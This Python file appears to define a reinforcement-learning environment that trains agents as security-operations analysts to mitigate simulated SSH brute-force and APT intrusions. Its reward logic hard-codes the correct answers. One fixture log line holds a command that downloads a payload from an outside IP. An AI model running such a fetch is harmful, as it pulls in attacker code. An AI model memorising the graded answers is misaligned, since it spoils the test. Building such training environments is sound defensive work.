from uuid import uuid4
from openenv.core.env_server.interfaces import Environment
from openenv.core.env_server.types import State
from models import CyberSocAction, CyberSocObservation

class CyberSocEnvironment(Environment):
    """
    Cyber SOC RL Environment.
    Agents act as SOC analysts mitigating threats across escalating difficulty levels.
    """
    SUPPORTS_CONCURRENT_SESSIONS: bool = True

    def __init__(self):
        self._state = State(episode_id=str(uuid4()), step_count=0)
        self.current_task_id = "task_1"
        self.current_score = 0.0
        self.max_steps = 10
        self.current_obs = CyberSocObservation()

    def reset(self, task_id: str = "task_1") -> CyberSocObservation:
        """Resets the environment and loads the specified threat scenario."""
        self._state = State(episode_id=str(uuid4()), step_count=0)
        self.current_task_id = task_id
        self.current_score = 0.0

        obs = CyberSocObservation()
        
        # Level 1: SSH Brute Force
        if task_id == "task_1":
            obs.syslogs = ["Failed password for root from 198.51.100.23"]
            obs.running_processes = [{"pid": "1", "name": "systemd"}, {"pid": "4491", "name": "sshd"}]
            obs.open_ports = [22, 80]
            
        # Level 3: APT Multi-vector attack
        elif task_id == "task_3":
            obs.syslogs = ["unusual command execution: wget http://104.198.14.52/payload"]
            obs.running_processes = [{"pid": "882", "name": "raksha-agent"}, {"pid": "2099", "name": "sh"}]
            obs.open_ports = [21, 22]

        self.current_obs = obs
        return self.current_obs

    def step(self, action: CyberSocAction) -> CyberSocObservation:  # type: ignore[override]
        """Executes the mitigation action and mutates the server state."""
        self._state.step_count += 1
        reward = 0.0
        done = False

        # State Mutation
        if action.action_type == "BLOCK_IP" and action.target not in self.current_obs.blocked_ips:
            self.current_obs.blocked_ips.append(action.target)
        elif action.action_type == "KILL_PID":
            self.current_obs.running_processes = [p for p in self.current_obs.running_processes if p["pid"] != action.target]
        elif action.action_type == "CLOSE_PORT":
            if int(action.target) in self.current_obs.open_ports:
                self.current_obs.open_ports.remove(int(action.target))

        # Reward Logic
        if self.current_task_id == "task_1":
            if "198.51.100.23" in self.current_obs.blocked_ips:
                reward = 1.0
                self.current_score = 1.0
                done = True
                
        elif self.current_task_id == "task_3":
            score = 0.0
            if not any(p["pid"] == "2099" for p in self.current_obs.running_processes): score += 0.4
            if "104.198.14.52" in self.current_obs.blocked_ips: score += 0.4
            if 21 not in self.current_obs.open_ports: score += 0.2
            reward = score
            self.current_score = score
            if score >= 0.99: done = True

        if self._state.step_count >= self.max_steps:
            done = True

        self.current_obs.reward = round(reward, 2)
        self.current_obs.done = done
        self.current_obs.metadata = {"steps": self._state.step_count}
        
        return self.current_obs

    @property
    def state(self) -> State:
        return self._state